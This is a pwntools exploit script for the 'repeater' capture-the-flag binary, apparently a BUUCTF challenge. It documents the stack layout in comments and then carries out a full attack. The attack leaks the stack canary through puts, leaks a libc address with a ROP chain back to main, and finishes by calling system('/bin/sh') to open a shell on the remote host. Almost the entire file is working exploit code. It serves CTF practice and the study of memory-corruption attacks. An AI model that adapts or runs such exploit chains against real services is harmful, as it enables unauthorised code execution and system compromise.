#!/usr/bin/env python3
# repeater (BUUCTF) — stack overflow + canary leak + ret2libc
#
# Protections: x86-64, No PIE (imagebase 0x400000), NX, Partial RELRO, Canary, stripped
#
# Vulnerability: main() reads 0x100 bytes into a 40-byte stack buffer:
#     buf    @ rbp-0x30  (offset 0)
#     canary @ rbp-0x08  (offset 0x28 = 40)
#     saved rbp @ rbp    (offset 0x30 = 48)
#     ret      @ rbp+8   (offset 0x38 = 56)
#   then puts(buf) leaks past the canary (canary low byte is 0x00, overwrite it
#   with one byte and puts prints the 7 remaining canary bytes). The read/puts/
#   scanf loop is repeatable, so we can leak then ret2libc in later iterations.
#
# Usage: fill HOST/PORT (remote CTF2 goes over ssl). For local check see exp_local.sh.

from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = "127.0.0.1"   # filled in by orchestrator for the remote target
PORT = 9997

elf = ELF('./repeater')
# Local libc (Debian glibc 2.43). For the remote target, point this at the
# libc attached to the challenge (BUUCTF original is glibc 2.23).
libc = ELF('/usr/lib/x86_64-linux-gnu/libc.so.6')

# fixed (No PIE) gadget / symbol addresses
POP_RDI = 0x400933   # pop rdi ; ret
RET     = 0x4005f9   # ret (stack alignment for system's movaps)
MAIN    = 0x4007d9
PUTS_PLT = elf.plt['puts']
PUTS_GOT = elf.got['puts']


def exploit(io):
    # ---- stage 1: leak canary ----
    io.recvuntil(b"Please enter it to me:")
    # 40 'A's fill buf, 1 extra byte overwrites canary's low byte (0x00)
    # so puts(buf) keeps printing: 'A'*40 + 'B' + canary[1..7] (+ saved rbp)
    io.send(b'A' * 40 + b'B')
    leak = io.recvuntil(b"\n", drop=True)
    canary = b'\x00' + leak[41:48]
    assert len(canary) == 8, "canary leak length wrong: %r" % leak
    log.success("canary = %#x" % u64(canary))

    # keep looping
    io.recvuntil(b"Do you want to continue?")
    io.sendline(b"0")

    # ---- stage 2: leak puts() real address, return to main ----
    io.recvuntil(b"Please enter it to me:")
    payload = b'A' * 40 + canary + b'B' * 8 \
        + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN)
    io.send(payload)
    io.recvuntil(b"Do you want to continue?")
    io.sendline(b"1")               # non-zero => exit loop, trigger ROP

    io.recvuntil(b"hah,you are so stupid!!!\n")
    puts_addr = u64(io.recvuntil(b"\n", drop=True).ljust(8, b'\x00'))
    log.success("puts   = %#x" % puts_addr)

    libc.address = puts_addr - libc.sym['puts']
    log.success("libc   = %#x" % libc.address)

    # ---- stage 3: system("/bin/sh") ----
    io.recvuntil(b"Please enter it to me:")
    binsh = next(libc.search(b"/bin/sh"))
    payload = b'A' * 40 + canary + b'B' * 8 \
        + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(libc.sym['system'])
    io.send(payload)
    io.recvuntil(b"Do you want to continue?")
    io.sendline(b"1")
    io.interactive()


if __name__ == '__main__':
    io = remote(HOST, PORT, ssl=True, sni=HOST)
    exploit(io)
